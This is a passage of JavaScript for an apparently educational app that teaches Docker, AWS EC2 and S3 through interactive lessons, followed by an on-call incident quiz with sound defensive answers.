    scene:{hl:[],layers:dl(['','','','','']),tag:'app:1.1',n:1,gone:0,port:true,vol:false,reg:0,cmd:'docker run -d -p 8080:3000 app:1.1',m:dmt('356 MB','5','1','—')}},
   {label:'Volume',tag:'DATA',title:'Keep data in a volume',text:'The first container was removed, and everything in its writable layer went with it. The new container mounts a named volume, which lives outside any container, so the data is still there.',idea:'Containers are disposable. Put anything you need to keep in a volume or an external database.',
    scene:{hl:[],layers:dl(['','','','','']),tag:'app:1.1',n:1,gone:1,port:false,vol:true,reg:0,cmd:'docker run -d -v db-data:/data app:1.1',m:[['Image size','356 MB','n'],['Containers','1 running','ok'],['Old container','removed','warn'],['Volume data','kept','ok']]}},
   {label:'Registry',tag:'SHARE',title:'A registry shares images',text:'docker push uploads the image to a registry. Another server runs docker pull and gets exactly the same layers, so the app behaves the same everywhere.',idea:'Registries store images by name and tag. Pin a version tag, because latest can change under you.',
    scene:{hl:[],layers:dl(['','','','','']),tag:'app:1.1',n:0,gone:0,port:false,vol:false,reg:2,cmd:'docker push registry.io/team/app:1.1',m:[['Pushed','app:1.1','ok'],['Pulled by','server B','ok'],['Layers sent','changed only','n'],['Same image','yes','ok']]}},
   {label:'Try it',tag:'PLAY',title:'Shrink the image, scale the containers',pg:true,text:'Add containers and see how little extra disk they cost. Switch the base image and the build style to shrink the image, then compare with the As VMs figure.',idea:'Slim or alpine bases and multi-stage builds cut image size, which speeds up pulls and deploys.'}
  ],
  pg:{
   init:function(){return {n:3,slim:true,multi:false}},scene:dockerScene,
   controls:function(p){return '<label class="ctl"><span>Containers <b id="v-n">'+p.n+'</b></span><input type="range" id="c-n" data-k="n" min="1" max="6" step="1" value="'+p.n+'"></label>'+
    '<label class="ctl chk"><input type="checkbox" id="c-slim" data-k="slim"'+(p.slim?' checked':'')+'> Slim base image</label>'+
    '<label class="ctl chk"><input type="checkbox" id="c-multi" data-k="multi"'+(p.multi?' checked':'')+'> Multi-stage build</label>'},
   set:function(p,k,v){p[k]=v},act:function(){}
  }
});

/* ===== AWS EC2 ===== */
var EC2T=[['t3.micro',2,1,0.0104],['t3.medium',2,4,0.0416],['t3.large',2,8,0.0832],['m6i.xlarge',4,16,0.192],['c6i.2xlarge',8,16,0.34],['r6i.2xlarge',8,64,0.504]];
var EC2_BUY=['On-demand','Savings plan','Spot'],EC2_MULT=[1,0.7,0.35];
function drawEC2(s){
  IOY=78;
  var o='',i,q=Qnew();
  if(s.buy){
    var rows=[['On-demand','$0.083 / hr',1,'amber','pay by the second'],['Savings plan','≈ $0.058 / hr',0.7,'green','1-3 yr term'],['Spot','≈ $0.029 / hr',0.35,'blue','2 min stop notice']];
    o+=chip(330,24,'t3.large · Linux · us-east-1 (approx.)');
    rows.forEach(function(r,k){
      var d=-6.8+k*6.8,cx=(10+d)/2,cy=(10-d)/2,hh=Math.round(110*r[2]),g=plat(cx-1.3,cy-1.3,2.6,2.6,'idle')+ibox(cx-0.9,cy-0.9,5,1.8,1.8,hh,r[3],{glow:'rgba(255,138,31,.35)'});
      var bp=P(cx,cy,0);
      g+=card(bp[0],bp[1]+56,r[0],[r[1],r[4]],'idle',142);
      Qadd(q,cx,cy,g);
    });
    return o+Qflush(q);
  }
  var vpc=s.vpc,ix=vpc?6.6:4.6,iy=vpc?2.0:2.2,tone=s.st==='running'?'ok':(s.st==='pending'?'wait':'idle');
  var rt=s.st==='running'?'ok':(s.st==='pending'?'warm':'dead');
  if(vpc){
    var vp=P(5.0,0.6,0);
    o+=ring(4.8,0.5,6.4,5.8,'#ff8a1f','8 6')+ring(5.2,0.9,5.6,5.0,'#8a96a5','3 5');
    o+=ic('cloud',vp[0]-8,vp[1]-22,30)+T(vp[0]+28,vp[1]-2,'VPC 10.0.0.0/16','lbl sm');
    o+=T(vp[0]+28,vp[1]+12,'public subnet 10.0.1.0/24','lbl sm');
    Qadd(q,0,5.2,plat(0,5.2,2,2,'idle')+bill('laptop',1,6.2,5,46));
    var lp=P(1,7.2,0);o+=T(lp[0],lp[1]+16,'you','lbl xs','middle');
    Qadd(q,3.4,4.5,plat(3.4,4.5,1.4,1.4,'run')+bill('globe',4.1,5.2,5,38));
    var gp=P(4.1,5.9,0);o+=T(gp[0],gp[1]+14,'IGW','lbl xs','middle');
    (s.req||[]).forEach(function(r){
      var off=(r.k-1)*0.35,a=r.ok?[[2.0,6.2+off],[4.1+off,6.2+off],[4.1+off,3.1+off],[ix,3.1+off]]:[[2.0,6.2+off],[4.1+off,6.2+off],[4.1+off,3.1+off],[5.6,3.1+off]];
      o+=pipe(a,r.ok?null:'dead');
      if(r.ok)o+=packet(pipeD(a),2.2,r.k*0.6,'c-req');else o+=xmark(5.7,3.1+off,6);
    });
  }else{
    var d1='M212,168 C290,168 300,178 340,186',d2='M212,204 C290,204 300,198 340,196';
    o+='<path d="'+d1+'" class="ln flow"/><path d="'+d2+'" class="ln flow"/>'+chip(130,168,'AMI: Amazon Linux')+chip(130,204,'type: '+s.type);
  }
  var g=plat(ix,iy,2.2,2.2,tone,s.st==='stopped');
  if(s.sg)g+=ring(ix-0.4,iy-0.4,3.0,3.0,'#3f8fd0','3 5',5.6);
  g+=rack(ix+0.4,iy+0.4,rt);
  var cp=P(ix+1.1,iy+1.1,0),top=P(ix+1.1,iy+1.1,44);
  Qadd(q,ix,iy,g);
  o+=Qflush(q);
  o+=card(cp[0]+30,40,'EC2 instance',[s.type+' · '+s.vcpu+' vCPU',s.mem+' GiB · '+s.st],tone==='idle'?'bad':tone,160)+leader(cp[0]+30,72,top[0],top[1]-4);
  if(s.sg){
    var sgp=P(ix+3.6,iy-0.9,6);
    o+=ic('shield',sgp[0]-6,sgp[1]-34,26)+T(sgp[0]+22,sgp[1]-16,'security group','lbl sm');
    var rl=[[s.sg.ssh===2?'SSH · any IP':(s.sg.ssh===1?'SSH · my IP':'SSH closed'),s.sg.ssh],['HTTP 80',s.sg.http],['MySQL 3306',s.sg.db]];
    rl.forEach(function(r,k){var w=r[0].length*8+38,dot=r[1]===0?'c-bad':(r[1]===2?'c-slow':'c-res');o+=chip(clamp(sgp[0]+80,w/2+8,640-w/2-8),sgp[1]+4+k*34,r[0],dot)});
  }
  if(s.ebs){
    var ep=P(ix+1.1,iy+3.8,0);
    o+=pipe([[ix+1.1,iy+2.2],[ix+1.1,iy+3.6]])+bill('disk',ix+1.1,iy+3.9,5,36)+T(ep[0],ep[1]+20,'EBS 8 GB gp3','lbl xs','middle');
  }
  if(s.ip)o+=chip(cp[0]+30,310,'private 10.0.1.25')+chip(cp[0]+30,344,'public 3.91.40.12');
  return o;
}
function ec2Scene(p){
  var t=EC2T[p.ti],price=t[3]*EC2_MULT[p.buy],mo=price*730,exp=p.db?['DB open to internet','bad']:(p.ssh?['SSH open to world','warn']:['locked down','ok']);
  return {st:'running',type:t[0],vcpu:t[1],mem:t[2],vpc:true,ebs:true,ip:false,sg:{ssh:p.ssh?2:1,http:p.http?1:0,db:p.db?2:0},
    req:[{k:0,ok:1},{k:1,ok:p.http?1:0},{k:2,ok:p.db?1:0}],
    m:[['vCPU / memory',t[1]+' / '+t[2]+' GiB','n'],['Price / hour','$'+price.toFixed(4),'n'],['Per month','≈ $'+(mo<10?mo.toFixed(2):Math.round(mo)),'n'],['Exposure',exp[0],exp[1]]]};
}
(function(){
  var base={st:'running',type:'t3.micro',vcpu:2,mem:1,vpc:false,ebs:false,ip:false,sg:null,req:[]};
  function sc(o){var r={},k;for(k in base)r[k]=base[k];for(k in o)r[k]=o[k];return r}
  var sgOn={ssh:1,http:1,db:0},reqs=[{k:0,ok:1},{k:1,ok:1},{k:2,ok:0}];
  LESSONS.push({
    id:'ec2',icon:'server',parts:[["laptop", {}, "You", "Connect from your own computer."], ["globe", {}, "Internet gateway", "The door between the VPC and the internet."], ["cloud", {}, "VPC", "Your private network in AWS."], ["shield", {}, "Security group", "A firewall around the instance."], ["server", {}, "EC2 instance", "A virtual server."], ["disk", {}, "EBS volume", "The instance's disk."]],group:'Cloud',name:'AWS EC2',
    blurb:'Launch a virtual server, put it on a network, lock it down with a security group, give it a disk, resize it and compare pricing models. Prices are approximate us-east-1 Linux rates.',
    legend:[['c-res','allowed or running'],['c-bad','blocked or stopped'],['c-slow','allowed from anywhere'],['c-queue','pending']],
    draw:drawEC2,metrics:function(s){return s.m},
    steps:[
     {label:'Launch',tag:'SETUP',title:'An instance is a virtual server',text:'Launching an EC2 instance means picking an AMI (the operating system image) and an instance type (how much CPU and memory). A t3.micro has 2 vCPUs and 1 GiB of memory and costs about a cent an hour.',idea:'Pick the smallest type that fits, then resize. Types are named family, generation and size, like t3.micro.',
      scene:sc({m:[['Instance type','t3.micro','n'],['vCPU / memory','2 / 1 GiB','n'],['Price','$0.0104 / hr','n'],['State','running','ok']]})},
     {label:'Network',tag:'VPC',title:'It lives inside a VPC',text:'The instance runs in a subnet of your Virtual Private Cloud, your own isolated network. An internet gateway connects the subnet to the internet, and the instance gets a private IP plus a public one.',idea:'The private IP is for traffic inside the VPC. A public IP or Elastic IP is needed to be reachable from the internet.',
      scene:sc({vpc:true,ip:true,m:[['VPC','10.0.0.0/16','n'],['Subnet','10.0.1.0/24','n'],['Private IP','10.0.1.25','n'],['Public IP','3.91.40.12','ok']]})},
     {label:'Firewall',tag:'SECURITY',title:'Security groups are the firewall',text:'A security group lists what is allowed in. Here SSH is open only to your IP, HTTP to everyone, and MySQL is not listed, so that traffic is dropped. The default is to deny all inbound traffic.',idea:'Do not open SSH or a database port to 0.0.0.0/0 unless you must. Allow only the sources that need access.',
      scene:sc({vpc:true,sg:sgOn,req:reqs,m:[['SSH 22','my IP only','ok'],['HTTP 80','allowed','ok'],['MySQL 3306','blocked','warn'],['State','running','ok']]})},
     {label:'Storage',tag:'EBS',title:'EBS gives it a disk',text:'The root disk is an EBS volume, network storage attached to the instance. It survives a stop and start. By default the root volume is deleted when you terminate the instance.',idea:'Stop pauses the instance and keeps the disk. Terminate destroys the instance and, by default, its root disk. Take snapshots for backups.',
      scene:sc({vpc:true,sg:sgOn,ebs:true,m:[['Root volume','8 GB gp3','n'],['On stop','data kept','ok'],['On terminate','deleted','warn'],['State','running','ok']]})},
     {label:'Resize',tag:'SCALE',title:'Stop, resize, start',text:'Change the instance type while it is stopped. Here t3.micro becomes t3.large with 8 GiB of memory. While stopped you pay for the EBS volume but not for compute.',idea:'Vertical scaling needs a restart. Horizontal scaling, adding more instances, does not.',
      scene:sc({vpc:true,sg:sgOn,ebs:true,st:'stopped',type:'t3.large',mem:8,m:[['Instance type','t3.large','n'],['vCPU / memory','2 / 8 GiB','n'],['Compute billing','paused','ok'],['State','stopped','warn']]})},
     {label:'Pricing',tag:'COST',title:'Pay less with the right pricing',text:'On-demand has no commitment. A Savings Plan gives a lower rate for a 1 or 3 year commitment. Spot uses spare capacity at a steep discount, but AWS can take it back with two minutes notice.',idea:'Use spot for fault-tolerant work such as batch jobs. Keep databases and single points of failure on on-demand or savings plans.',
      scene:sc({buy:true,m:[['On-demand','$0.083 / hr','n'],['Savings plan','≈ $0.058 / hr','ok'],['Spot','≈ $0.029 / hr','warn'],['On-demand / month','≈ $61','n']]})},
     {label:'Try it',tag:'PLAY',title:'Configure your own instance',pg:true,text:'Pick an instance type, change who can reach it and choose a pricing model. The cost and exposure tiles update as you go.',idea:'Turn on SSH from anywhere and watch the exposure warning. Then try the Spot price.'}
    ],
    pg:{
     init:function(){return {ti:0,ssh:false,http:true,db:false,buy:0}},scene:ec2Scene,
     fmt:{ti:function(v){return EC2T[v][0]},buy:function(v){return EC2_BUY[v]}},
     controls:function(p){return '<label class="ctl"><span>Instance type <b id="v-ti">'+EC2T[p.ti][0]+'</b></span><input type="range" id="c-ti" data-k="ti" min="0" max="5" step="1" value="'+p.ti+'"></label>'+
      '<label class="ctl"><span>Pricing <b id="v-buy">'+EC2_BUY[p.buy]+'</b></span><input type="range" id="c-buy" data-k="buy" min="0" max="2" step="1" value="'+p.buy+'"></label>'+
      '<label class="ctl chk"><input type="checkbox" id="c-ssh" data-k="ssh"'+(p.ssh?' checked':'')+'> SSH from anywhere</label>'+
      '<label class="ctl chk"><input type="checkbox" id="c-http" data-k="http"'+(p.http?' checked':'')+'> Allow HTTP 80</label>'+
      '<label class="ctl chk"><input type="checkbox" id="c-db" data-k="db"'+(p.db?' checked':'')+'> Open MySQL 3306</label>'},
     set:function(p,k,v){p[k]=v},act:function(){}
    }
  });
})();

/* ===== AWS S3 ===== */
var FICON={png:'img',pdf:'pdf',html:'html',gz:'doc'};
var S3_RIGHT_IC={'one object':'file','who can read':'lock','presigned URL':'clock','report.pdf':'layers','storage classes':'bucket','lifecycle rule':'clock'};
var FICON={png:'img',pdf:'pdf',html:'html',gz:'doc'};
var S3_RIGHT_IC={'one object':'file','who can read':'lock','presigned URL':'clock','report.pdf':'layers','storage classes':'bucket','lifecycle rule':'clock'};
var FICON={png:'img',pdf:'pdf',html:'html',gz:'doc'};
var S3_RIGHT_IC={'one object':'file','who can read':'lock','presigned URL':'clock','report.pdf':'layers','storage classes':'bucket','lifecycle rule':'clock'};
var FICON={png:'img',pdf:'pdf',html:'html',gz:'doc'};
var S3_RIGHT_IC={'one object':'file','who can read':'lock','presigned URL':'clock','report.pdf':'layers','storage classes':'bucket','lifecycle rule':'clock'};
var FICON={png:'img',pdf:'pdf',html:'html',gz:'doc'};
var S3_RIGHT_IC={'one object':'file','who can read':'lock','presigned URL':'clock','report.pdf':'layers','storage classes':'bucket','lifecycle rule':'clock'};
var FICON={png:'img',pdf:'pdf',html:'html',gz:'doc'};
var S3_RIGHT_IC={'one object':'file','who can read':'lock','presigned URL':'clock','report.pdf':'layers','storage classes':'bucket','lifecycle rule':'clock'};
function drawS3(s){
  var o='',i,cnt={app:0,pub:0},q=Qnew();
  (s.req||[]).forEach(function(r){
    var ly=r.f==='app'?96:284,ex=r.ok?244:226,d='M112,'+ly+' L'+ex+','+ly;
    o+='<path d="'+d+'" class="ln'+(r.ok?'':' dead')+'"/>';
    if(r.ok)o+=packet(d,1.6,cnt[r.f]*0.5,r.c||'c-res');else o+='<path d="M220,'+(ly-7)+' l12,14 m0,-14 l-12,14" class="cross"/>';
  });
  var ap=G(63,100),up=G(63,288);
  Qadd(q,ap[0],ap[1],plat(ap[0]-1.1,ap[1]-1.1,2.2,2.2,'ok')+rack(ap[0]-0.7,ap[1]-0.7,'ok'));
  o+=T(63,150,'app · IAM role','lbl xs','middle');
  Qadd(q,up[0],up[1],plat(up[0]-1.1,up[1]-1.1,2.2,2.2,'idle')+bill('user',up[0],up[1],5,44,{k:1}));
  o+=T(63,338,'public user','lbl xs','middle');
  o=Qflush(q)+o;
  var blocked=s.acc.indexOf('blocked')>-1;
  o+=pop(box(244,30,190,320,'bx',14)+T(260,56,'my-app-assets','lbl')+T(260,76,s.acc,'lbl sm')+cyl(406,66,17,26,'teal','rgba(255,138,31,.5)')+(blocked?ic('lock',398,46,18):''));
  s.objs.forEach(function(ob,k){
    var y=92+k*46,ext=ob.k.split('.').pop();
    o+=pop('<rect x="258" y="'+y+'" width="162" height="36" rx="8" class="bx '+(ob.st||'')+'" style="stroke-width:1.6"/>'+ic('file',264,y+6,24,{t:FICON[ext]||'doc'})+T(294,y+23,ob.k,'lbl xs')+T(412,y+23,ob.b,'lbl sm','end'));
  });
  (s.req||[]).forEach(function(r){
    var ly=r.f==='app'?96:284,cy=ly+30+cnt[r.f]*30;cnt[r.f]++;
    o+=chip(178,cy,r.t,r.ok?'c-res':'c-bad');
  });
  if(s.clock)o+=chip(100,372,'15 min link','c-queue');
  var st={ok:'st-pass',bad:'st-fail',run:'st-run'},ri=S3_RIGHT_IC[s.right.title];
  var rg=box(458,30,166,320,'bx',12)+T(472,56,s.right.title,'lbl xs')+(ri?ic(ri,590,34,26):'');
  s.right.rows.forEach(function(r,k){
    var y=76+k*52;
    rg+='<rect x="472" y="'+y+'" width="138" height="44" rx="8" class="bx '+(st[r[2]]||'')+'" style="stroke-width:1.6"/>'+T(482,y+19,r[0],'lbl xs')+T(482,y+35,r[1],'lbl sm');
  });
  o+=pop(rg);
  return o;
}
function s3Scene(p){
  var gone=p.del&&!p.ver,marker=p.del&&p.ver,objs=[{k:'img/logo.png',b:'v1'},{k:'index.html',b:'v1'}],rows=[],k;
  if(!gone)objs.splice(1,0,marker?{k:'docs/report.pdf',b:'del',st:'st-fail'}:{k:'docs/report.pdf',b:p.ver?'v'+p.n:'v1'});
  if(gone)rows.push(['gone','no versions kept','bad']);
  else{
    if(marker)rows.push(['delete marker','current','bad']);
    if(p.ver){for(k=p.n;k>=1&&rows.length<4;k--)rows.push(['v'+k,marker?'hidden':(k===p.n?'current':'older'),(!marker&&k===p.n)?'ok':''])}
    else rows.push(['v1','current','ok']);
  }
  var rc=gone?'404':(p.last?p.last:'—');
  return {objs:objs,acc:p.block?'public: blocked':'public: open',req:p.req,clock:false,right:{title:'report.pdf',rows:rows},
    m:[['Visible objects',String(objs.length),'n'],['Versions kept',gone?'0':String(p.ver?p.n:1),'n'],['Public access',p.block?'blocked':'open',p.block?'ok':'warn'],['Last response',p.last||'—',p.last==='200'?'ok':(p.last?'bad':'n')]]};
}
(function(){
  var O3=[{k:'img/logo.png',b:'v1'},{k:'docs/report.pdf',b:'v1'},{k:'index.html',b:'v1'}];
  function R(t,rows){return {title:t,rows:rows}}
  function sc(o){var r={objs:O3,acc:'public: blocked',req:[],clock:false},k;for(k in o)r[k]=o[k];return r}
  var appGet={f:'app',t:'GET 200',ok:1,c:'c-res'},appPut={f:'app',t:'PUT 200',ok:1,c:'c-req'};
  LESSONS.push({
    id:'s3',icon:'bucket',parts:[["bucket", {}, "Bucket", "A container for objects with a unique name."], ["file", {"t": "img"}, "Object", "A file plus a key and metadata."], ["lock", {}, "Block public access", "A master switch against public reads."], ["clock", {}, "Presigned URL", "A temporary link to one object."], ["user", {}, "Public user", "Someone with no AWS permissions."], ["server", {}, "App with IAM role", "Your server, allowed by role not by key."]],group:'Cloud',name:'AWS S3',
    blurb:'Learn how object storage works: buckets and keys, who can read what, temporary links, versioning, storage classes and lifecycle rules. Prices are approximate us-east-1 rates.',
    legend:[['c-req','write'],['c-res','read'],['c-bad','denied or not found'],['c-queue','time limited']],
    draw:drawS3,metrics:function(s){return s.m},
    steps:[
     {label:'Bucket',tag:'SETUP',title:'A bucket holds objects',text:'S3 is object storage. A bucket is a container with a globally unique name, and each object in it is found by its key, such as img/logo.png. The slash is part of the name; there are no real folders.',idea:'S3 is a key-to-bytes store, not a file system. A prefix like docs/ just groups keys.',
      scene:sc({right:R('one object',[['key','img/logo.png',''],['value','84 KB of bytes',''],['metadata','image/png, tags',''],['version','versioning off','']]),m:[['Objects','3','n'],['Stored','1.2 MB','n'],['Public access','blocked','ok'],['Requests','—','n']]})},
     {label:'Put and Get',tag:'API',title:'Everything is an HTTP request',text:'Your app uploads with PUT and downloads with GET over HTTPS. Each call is signed with credentials from an IAM role, so S3 knows who is asking. Both calls here succeed with status 200.',idea:'Use an IAM role on the server instead of storing access keys in code.',
      scene:sc({req:[appPut,appGet],right:R('HTTP verbs',[['PUT','upload an object',''],['GET','download it',''],['DELETE','remove it',''],['LIST','keys by prefix','']]),m:[['Requests','2','n'],['PUT','200','ok'],['GET','200','ok'],['Objects','3','n']]})},
     {label:'Private',tag:'ACCESS',title:'Private by default',text:'A new bucket denies everyone except identities you allow. The app role can read, but an anonymous public GET returns 403 Forbidden. Block Public Access adds a second lock that stops a mistaken policy from exposing data.',idea:'Most S3 data leaks come from buckets made public by mistake. Keep Block Public Access on.',
      scene:sc({req:[appGet,{f:'pub',t:'GET 403',ok:0}],right:R('who can read',[['Block public access','ON','ok'],['IAM role','allows the app','ok'],['Public user','no permission','bad']]),m:[['Public access','blocked','ok'],['Last public GET','403','bad'],['App GET','200','ok'],['Objects','3','n']]})},
     {label:'Signed URL',tag:'SHARE',title:'Share one file with a temporary link',text:'To let a customer download one report without making anything public, your app creates a presigned URL. It carries a signature and an expiry time, here 15 minutes. After that it stops working.',idea:'A presigned URL grants one action on one object for a limited time, using the permissions of whoever signed it.',
      scene:sc({req:[{f:'app',t:'sign URL',ok:1,c:'c-req'},{f:'pub',t:'URL 200',ok:1,c:'c-res'}],clock:true,right:R('presigned URL',[['made by','your app',''],['expires','in 15 minutes','run'],['allows','one GET only',''],['bucket','still private','ok']]),m:[['Public access','blocked','ok'],['Link lifetime','15 min','warn'],['Last public GET','200','ok'],['Objects','3','n']]})},
     {label:'Versioning',tag:'SAFETY',title:'Versioning keeps every overwrite',text:'With versioning on, uploading report.pdf again does not replace the old file. It creates a new version and keeps the previous ones, so a bad upload can be rolled back.',idea:'Versioning protects against overwrites and deletes. You pay for every stored version, so pair it with a lifecycle rule.',
      scene:sc({objs:[{k:'img/logo.png',b:'v1'},{k:'docs/report.pdf',b:'v3'},{k:'index.html',b:'v1'}],req:[appPut],right:R('report.pdf',[['v3','current','ok'],['v2','older',''],['v1','older','']]),m:[['Versions','3','ok'],['Current','v3','n'],['Rollback','possible','ok'],['Objects','3','n']]})},
     {label:'Delete',tag:'SAFETY',title:'A delete only adds a marker',text:'Deleting a versioned object adds a delete marker on top. A GET now returns 404, but all three versions are still stored. Remove the marker and the file is back.',idea:'Without versioning, a delete is permanent. With it, deleting is reversible.',
      scene:sc({objs:[{k:'img/logo.png',b:'v1'},{k:'docs/report.pdf',b:'del',st:'st-fail'},{k:'index.html',b:'v1'}],req:[{f:'app',t:'DELETE 204',ok:1,c:'c-req'}],right:R('report.pdf',[['delete marker','current','bad'],['v3','hidden',''],['v2','hidden',''],['v1','hidden','']]),m:[['GET report.pdf','404','bad'],['Versions kept','3','ok'],['Visible objects','2','warn'],['Recover','remove marker','n']]})},
     {label:'Classes',tag:'COST',title:'Cheaper classes for colder data',text:'S3 Standard is for data you read often. Infrequent Access, Glacier Instant Retrieval and Deep Archive cost less to store but charge for retrieval or take longer to read. Storing 1,000 GB ranges from about $23 to about $1 a month.',idea:'Pick the class by how often you read the data, not by how important it is.',
      scene:sc({right:R('storage classes',[['Standard','$23 / 1,000 GB','run'],['Standard-IA','$12.50 / 1,000 GB',''],['Glacier Instant','$4 / 1,000 GB',''],['Deep Archive','$1 / 1,000 GB','']]),m:[['Standard','$23 / mo','n'],['Standard-IA','$12.50 / mo','n'],['Glacier Instant','$4 / mo','n'],['Deep Archive','$1 / mo','ok']]})},
     {label:'Lifecycle',tag:'COST',title:'Lifecycle rules move data for you',text:'A lifecycle rule moves objects to cheaper classes as they age, then deletes them. Logs start in Standard, move to Infrequent Access after 30 days, Glacier after 90 and are deleted after a year, without any code.',idea:'Write the rule once. S3 applies it to every object, including new ones.',
      scene:sc({objs:[{k:'logs/new.gz',b:'Std'},{k:'logs/mar.gz',b:'IA',st:'st-run'},{k:'logs/jan.gz',b:'Glacier',st:'st-pass'}],right:R('lifecycle rule',[['day 0','Standard','ok'],['day 30','→ Standard-IA',''],['day 90','→ Glacier Instant',''],['day 365','→ delete','']]),m:[['Rule','30 / 90 / 365 days','n'],['Saving','up to ~95%','ok'],['Retrieval','slower','warn'],['Code needed','none','ok']]})},
     {label:'Try it',tag:'PLAY',title:'Break a bucket safely',pg:true,text:'Toggle Block Public Access and versioning, then try a public GET, overwrite the report and delete it. Compare what you can recover with versioning on and off.',idea:'Turn versioning off, delete the report, then try Restore. Now repeat with versioning on.'}
    ],
    pg:{
     init:function(){return {block:true,ver:false,n:1,del:false,last:null,req:[]}},scene:s3Scene,
     controls:function(p){return '<label class="ctl chk"><input type="checkbox" id="c-block" data-k="block"'+(p.block?' checked':'')+'> Block public access</label>'+
      '<label class="ctl chk"><input type="checkbox" id="c-ver" data-k="ver"'+(p.ver?' checked':'')+'> Versioning</label>'+
      '<button class="btn" type="button" data-act="pub">Public GET</button><button class="btn" type="button" data-act="put">Upload / overwrite</button><button class="btn" type="button" data-act="del">Delete</button><button class="btn run" type="button" data-act="restore">Restore</button><p class="msg" id="pgmsg">Try a public GET with Block public access on, then off.</p>'},
     set:function(p,k,v){p[k]=v},
     act:function(p,a){
       var gone=p.del&&!p.ver,marker=p.del&&p.ver;
       if(a==='pub'){
         var res=(gone||marker)?'404':(p.block?'403':'200');
         p.last=res;p.req=[{f:'pub',t:'GET '+res,ok:res==='200'}];
         kmsg(res==='200'?'200: the file was served to an anonymous user.':(res==='403'?'403: access denied because public access is blocked.':'404: the object does not exist as far as GET is concerned.'));
       }else if(a==='put'){
         if(p.del){p.del=false;if(p.ver)p.n++;else p.n=1;kmsg(p.ver?'New version uploaded on top of the delete marker.':'Uploaded report.pdf as a new object.')}
         else if(p.ver){p.n++;kmsg('Saved as version v'+p.n+'. Older versions are kept.')}
         else kmsg('Overwritten in place. The old content is gone.');
         p.req=[{f:'app',t:'PUT 200',ok:1,c:'c-req'}];
       }else if(a==='del'){
         if(gone){kmsg('Already deleted.');return}
         p.del=true;p.req=[{f:'app',t:'DELETE 204',ok:1,c:'c-req'}];
         kmsg(p.ver?'A delete marker was added. Older versions are still stored.':'Deleted permanently. No versions were kept.');
       }else if(a==='restore'){
         if(!p.del){kmsg('Nothing to restore: the object is not deleted.');return}
         if(!p.ver){kmsg('Versioning was off, so nothing can be restored.');return}
         p.del=false;p.req=[{f:'app',t:'DELETE 204',ok:1,c:'c-req'}];kmsg('Delete marker removed. report.pdf is back.');
       }
     }
    }
  });
})();

/* =========================================================
   INCIDENT ROOM: an on-call game
   ========================================================= */
var INC=[
 {tag:'CPU 98%',err:'timeout',icon:'server',alert:'CPU is at 98% on all 3 web servers and pages take 12 seconds to load.',clue:'A marketing email went out 10 minutes ago. Traffic is 5x normal.',opts:['Add more servers or let autoscaling add them','Restart every server at once','Delete old log files'],ok:0,why:'The servers are healthy but overloaded. Scaling out spreads the extra traffic. Restarting all servers at once would drop every user for a while and the load would return.'},
 {tag:'disk 100%',err:'disk full',icon:'disk',alert:'The app cannot save uploads. Error: "No space left on device".',clue:'The disk was at 60% last week. /var/log is 38 GB.',opts:['Reboot the server','Free the space: compress or delete old logs, then set up log rotation','Upgrade to a bigger CPU'],ok:1,why:'Logs filled the disk. Clear space now and add log rotation so it cannot happen again. A reboot does not delete files and CPU is not the problem.'},
 {tag:'errors 40%',err:'HTTP 500',icon:'rocket',alert:'Error rate jumped from 1% to 40% two minutes after version 2.3 was deployed.',clue:'Version 2.2 ran fine for weeks. Nothing else changed.',opts:['Add more servers','Wait and see if it settles','Roll back to version 2.2'],ok:2,why:'A fresh deploy plus a sudden error spike points at the new version. Roll back first to stop the damage, then debug 2.3 calmly.'},
 {tag:'CrashLoop',err:'crash loop',icon:'pod',alert:'A Kubernetes pod shows CrashLoopBackOff and has restarted 14 times.',clue:'The image was updated an hour ago.',opts:['Read the previous container logs and describe the pod','Delete the whole node','Ignore it, Kubernetes will fix itself'],ok:0,why:'kubectl logs --previous and kubectl describe pod show why it exits: bad config, missing secret, failing probe or out-of-memory. Restarting forever never fixes a bug.'},
 {tag:'cert expired',err:'TLS error',icon:'lock',alert:'Browsers show "Your connection is not private". The HTTPS certificate expired this morning.',clue:'Nobody renewed it by hand.',opts:['Turn HTTPS off so the warning goes away','Renew the certificate now, then automate renewal','Restart the database'],ok:1,why:'Renew now and automate it (for example with ACME). Turning HTTPS off exposes users and makes things worse.'},
 {tag:'key leaked',err:'exposed',icon:'key',alert:'Someone committed an AWS access key to a public GitHub repository.',clue:'The commit is 3 minutes old and the repo is small.',opts:['Revoke or rotate the key immediately, then check activity logs','Delete the commit and hope nobody saw it','Wait, the repo has few visitors'],ok:0,why:'Bots scan public repos within seconds. Deleting the commit does not remove copies. Revoke the key first, then review CloudTrail for misuse.'},
 {tag:'bucket public',err:'public read',icon:'bucket',alert:'A storage bucket holding customer invoices can be opened by anyone with the link.',clue:'Block Public Access is OFF for this bucket.',opts:['Rename the bucket','Turn on Block Public Access and review the bucket policy','Turn on versioning'],ok:1,why:'Block Public Access is the master switch. Then fix the policy and check access logs to see who read the files.'},
 {tag:'conn maxed',err:'too many conn',icon:'db',alert:'The database says "too many connections" and the app returns errors.',clue:'Each web request opens a new connection and never closes it.',opts:['Add more web servers','Use a connection pool and close connections properly','Turn the database off for a minute'],ok:1,why:'More web servers would open even more connections. A pool reuses a small set of connections and the leak must be fixed.'},
 {tag:'DDoS',err:'503 flood',icon:'firewall',alert:'2 million requests per minute are hitting the login page from thousands of different IPs.',clue:'Normal traffic is 2 000 requests per minute.',opts:['Block the first IP you see','Put a CDN or WAF in front and add rate limits','Shut the site down for a week'],ok:1,why:'The traffic comes from many addresses, so blocking one IP does nothing. A CDN or WAF absorbs and filters it, and rate limits protect the login.'},
 {tag:'memory leak',err:'OOM killed',icon:'server',alert:'The service is killed for running out of memory about every 6 hours.',clue:'Memory climbs in a straight line after each restart.',opts:['Profile for a memory leak and set a memory limit with alerts','Add a cron job to reboot it forever','Buy a faster CPU'],ok:0,why:'A steady climb means a leak. A reboot only hides it. Find the leak and add limits and alerts so you hear about it early.'},
 {tag:'DNS fail',err:'NXDOMAIN',icon:'globe',alert:'Users cannot open shop.example.com, but opening the server IP address directly works.',clue:'The DNS record was edited yesterday.',opts:['Reinstall the operating system','Check the DNS records (A or CNAME) and their TTL','Add more pods'],ok:1,why:'The server is fine because the IP works. The name is not pointing to it, so look at the DNS record and how long old answers are cached (TTL).'},
 {tag:'CI red',err:'build failed',icon:'flask',alert:'The pipeline is red on the main branch after a merge. Tests fail.',clue:'Three more merges are waiting and a release is due today.',opts:['Skip the tests just this once','Stop merging, then revert or fix the change','Delete the failing tests'],ok:1,why:'A red main branch blocks everyone. Revert or fix quickly. Skipping or deleting tests ships bugs and hides the problem.'},
